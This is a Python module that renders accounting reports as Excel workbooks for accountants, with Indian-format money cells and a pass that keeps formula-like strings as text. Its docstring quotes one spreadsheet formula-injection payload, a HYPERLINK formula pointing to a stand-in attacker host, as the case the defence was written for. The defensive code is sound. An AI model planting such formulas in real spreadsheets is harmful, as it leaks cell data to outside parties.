"""A live report as a spreadsheet a CA can sort, filter and add up (accounting-16).

THE SECOND RENDERER of the `ReportDocument` the PDF is drawn from
(`services/report_pdf_service.py`), so the two cannot disagree with each other
and neither can disagree with the screen the figures were copied from.

THE RULES, all of which `apps/web/lib/export/xlsx.ts` already holds for the
browser's own exports and are restated here because this is the second
implementation of them and a spreadsheet is exactly where a reader adds a
column up:

    A MONEY CELL IS A NUMBER. A figure written as text is skipped by `=SUM()`,
    so a CA who selects the amount column of an exported ledger and asks for a
    total gets 0 with nothing to say why. The value is RUPEES as a number —
    `Decimal(paise) / 100`, exact for every integer, never a float — and the
    format string tells Excel how to DISPLAY it.

    INDIAN GROUPING IN THE FORMAT STRING (decision D6). Excel has no
    locale-free way to say it, so it is the three-condition form the Indian
    Excel community uses: above a crore, above a lakh, and below. The string is
    the same one the browser exports use; `tests/test_report_export_*` asserts
    the two are equal so one cannot drift.

    A FIGURE NOBODY HOLDS IS AN EMPTY CELL, NOT A ZERO. `None` writes nothing.

    TEXT IS TEXT, NEVER A FORMULA SOMEBODY ELSE WROTE. openpyxl turns any
    string that begins with "=" into a live formula, and a ledger's narration
    and reference come from bank statements and from the counterparty ("UPI
    remark"), so `=HYPERLINK("http://evil.example/?x="&A1,"click")` arrived in
    the Particulars column as a clickable cell that leaks its neighbour. The
    workbook is handed to a bank or an auditor who opens it in Excel. A string
    beginning with `=`, `+`, `-`, `@`, a tab or a carriage return (the
    characters OWASP names, and the last two are ones Excel strips before it
    decides) is written as a STRING cell with Excel's own quote-prefix flag, so
    it also stays text when somebody presses F2 and Enter on it, and the value
    itself is left exactly as it was received: no apostrophe is spliced into
    the text. It is done ONCE, over every cell of every sheet at the point of
    saving (`_keep_text_as_text`), and not at each place a string is written,
    because the Details sheet carries the firm's name, the client's name and
    the caveats, which people typed, and a fifth writer added later would
    otherwise have to remember it.

    THE HEADER ROW FREEZES AND THE COLUMNS ARE WIDE ENOUGH. A ledger whose
    particulars are clipped to eight characters is not a ledger.

A BALANCE KEEPS ITS SIGN. The PDF prints a ledger balance as `1,000.00 Dr`; a
spreadsheet cannot add that up, so the cell is the signed number, debit-positive,
and the header says so.

THE DATA SHEETS CARRY DATA ONLY. The practice, the client, the period and the
caveats go on a sheet of their own ("Details") so that every data sheet has its
header on row 1 and can be pivoted without deleting a title block first; the
print header of each data sheet still names the client and the report.
"""
from __future__ import annotations

import io
import re
from datetime import date
from decimal import Decimal

from openpyxl import Workbook
from openpyxl.cell.cell import ILLEGAL_CHARACTERS_RE
from openpyxl.styles import Alignment, Font, PatternFill
from openpyxl.utils import get_column_letter

from core.ist_clock import ist_today
from domain.firm.identity import gstin_of
from domain.reporting.export_builders import sheet_name as _safe_sheet_name
from domain.reporting.export_document import (
    BALANCE, DATE, EMPHASIS, INT, MONEY, SECTION, ReportDocument, cell_text,
)
from services import pdf_style

#: Excel's number format for Indian grouping with two decimals. The same string
#: as `INR_FORMAT` in apps/web/lib/export/xlsx.ts, pinned equal by a test.
INR_FORMAT = '[>=10000000]##\\,##\\,##\\,##0.00;[>=100000]##\\,##\\,##0.00;##,##0.00'

#: A day as the screens write one, on a cell that holds a real date.
DAY_FORMAT = "dd mmm yyyy"

XLSX_MEDIA_TYPE = "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet"

_HUNDRED = Decimal(100)
_MIN_WIDTH, _MAX_WIDTH = 10, 60
_WIDTH_SAMPLE = 500          # rows read to size a column; the rest cannot widen it much


def rupees(paise: int) -> Decimal:
    """Integer paise as rupees, exactly. A Decimal, never a float."""
    return Decimal(int(paise)) / _HUNDRED


def _day(value):
    """A stored day as the date a spreadsheet sorts by, or the words that stand in its place (a total's label) as they are."""
    try:
        return date.fromisoformat(value)
    except ValueError:
        return _xml_safe(value)


def _hex(token: str) -> str:
    return token.lstrip("#")


def _label(col) -> str:
    return f"{col.label} (Dr +, Cr -)" if col.kind == BALANCE else col.label


#: The first characters that make a spreadsheet read a string as a formula. A
#: tab or a carriage return is stripped by Excel before it decides, so a string
#: that starts with one and then `=` is a formula all the same.
_FORMULA_TRIGGERS = ("=", "+", "-", "@", "\t", "\r")


def _keep_text_as_text(wb: Workbook) -> None:
    """Make every string that could be read as a formula a TEXT cell.

    Only strings are touched. A number is a `Decimal` or an `int` and never
    starts with anything, so a negative balance stays a number `=SUM()` can add;
    and a string that does not begin with a trigger gains nothing at all, so
    ordinary narration is byte for byte what it was.
    """
    for ws in wb.worksheets:
        for row in ws.iter_rows():
            for cell in row:
                value = cell.value
                if isinstance(value, str) and value.startswith(_FORMULA_TRIGGERS):
                    # `data_type` first: assigning the value had already chosen
                    # "f" for a string beginning "=", and the writer goes by it.
                    cell.data_type = "s"
                    cell.quotePrefix = True


def _xml_safe(value):
    """A string without the characters a spreadsheet file cannot hold (the C0 controls but tab, line feed and carriage return).

    openpyxl RAISES on one at the moment a cell is written, so a ledger narration, a client's name or a CA's typed answer carrying a
    vertical tab (what a Word soft line break pastes as) or a bell made the whole download a 500. The character is dropped and
    nothing else about the text is touched; it is done where a string is written because the refusal is at the write, and a
    string any reader typed can carry one. A number, a Decimal and None are returned as they are."""
    return ILLEGAL_CHARACTERS_RE.sub("", value) if isinstance(value, str) else value


def _held(kind: str, value):
    """What a cell HOLDS: rupees as a number, a day as a date, a count as a count, and words with the characters a file cannot carry taken out."""
    if value is None:
        return None
    if kind in (MONEY, BALANCE):
        return rupees(value)
    if kind == INT:
        return int(value)
    return _day(value) if kind == DATE else _xml_safe(value)


def _unique_sheet(wb: Workbook, wanted: str) -> str:
    """A sheet name Excel accepts that is not already in the workbook."""
    base = _safe_sheet_name(wanted)
    name, n = base, 2
    existing = {ws.title for ws in wb.worksheets}
    while name in existing:
        suffix = f" ({n})"
        name = base[: 31 - len(suffix)] + suffix
        n += 1
    return name


def build_report_xlsx(doc: ReportDocument, *, holder: dict, firm: dict,
                      generated_on: str | None = None) -> bytes:
    client_name = (holder.get("legal_name") or holder.get("trade_name")
                   or holder.get("client_name") or "")
    wb = Workbook()
    wb.remove(wb.active)
    wb.properties.title = _xml_safe(f"{doc.title} - {client_name}".strip(" -"))
    wb.properties.creator = _xml_safe(firm.get("name") or "")

    head_fill = PatternFill("solid", fgColor=_hex(pdf_style.INK))
    head_font = Font(bold=True, color="FFFFFF")
    band_fill = PatternFill("solid", fgColor=_hex(pdf_style.MUTED))
    bold = Font(bold=True)

    for index, tbl in enumerate(doc.tables):
        if len(doc.tables) == 1:
            wanted = doc.sheet_name
        else:
            wanted = tbl.heading or f"{doc.sheet_name} {index + 1}"
        ws = wb.create_sheet(_unique_sheet(wb, wanted))
        ws.append([_label(c) for c in tbl.columns])
        for cell in ws[1]:
            cell.font, cell.fill = head_font, head_fill
            cell.alignment = Alignment(vertical="center", wrap_text=True)

        widths = [len(_label(c)) for c in tbl.columns]
        for r, row in enumerate(tbl.rows, start=2):
            values = []
            for i, (col, value) in enumerate(zip(tbl.columns, row.cells, strict=False)):
                values.append(_held(col.kind, value))
                if r - 2 < _WIDTH_SAMPLE:
                    widths[i] = max(widths[i], len(cell_text(col.kind, value)))
            ws.append(values)
            for i, col in enumerate(tbl.columns, start=1):
                cell = ws.cell(row=r, column=i)
                if isinstance(cell.value, (Decimal, date)):
                    cell.number_format = INR_FORMAT if col.kind in (MONEY, BALANCE) else DAY_FORMAT
                if row.style in (EMPHASIS, SECTION):
                    cell.font = bold
                    cell.fill = band_fill
        for i, w in enumerate(widths, start=1):
            ws.column_dimensions[get_column_letter(i)].width = max(
                _MIN_WIDTH, min(_MAX_WIDTH, w + 2))
        ws.freeze_panes = "A2"
        ws.oddHeader.center.text = f"{client_name} - {doc.title}".strip(" -")
        ws.page_setup.orientation = "landscape" if doc.landscape else "portrait"
        ws.page_setup.fitToWidth = 1
        ws.page_setup.fitToHeight = 0
        ws.sheet_properties.pageSetUpPr.fitToPage = True
        ws.print_title_rows = "1:1"

    # ── The sheet that says what this is ─────────────────────────────────────
    info = wb.create_sheet(_unique_sheet(wb, "Details"))
    firm_gstin = gstin_of(firm)
    lines: list[tuple[str, str]] = [
        ("Prepared by", firm.get("name") or ""),
        ("Practice GSTIN", firm_gstin or ""),
        ("Client", client_name),
        ("Client GSTIN", holder.get("gstin") or ""),
        ("Client PAN", holder.get("pan") or ""),
        ("Report", doc.title + (f" - {doc.subject}" if doc.subject else "")),
        ("Period", doc.period),
        ("Currency", "INR; amounts are rupees, held to the paisa"),
        ("Generated on", f"{generated_on or ist_today().isoformat()} (IST)"),
    ]
    lines.extend(doc.meta)
    for key, value in lines:
        if value:
            info.append([key, _xml_safe(value)])
    info.append([])
    for note in doc.notes:
        info.append(["Note", _xml_safe(note)])
    info.column_dimensions["A"].width = 18
    info.column_dimensions["B"].width = 100
    for row in info.iter_rows(min_col=1, max_col=1):
        for cell in row:
            if cell.value:
                cell.font = bold
    for row in info.iter_rows(min_col=2, max_col=2):
        for cell in row:
            cell.alignment = Alignment(wrap_text=True, vertical="top")

    _keep_text_as_text(wb)
    out = io.BytesIO()
    wb.save(out)
    return out.getvalue()


_FILENAME_SAFE = re.compile(r"[^A-Za-z0-9._-]+")


def filename_for(stem: str, ext: str) -> str:
    return f"{_FILENAME_SAFE.sub('-', stem).strip('-') or 'report'}.{ext}"
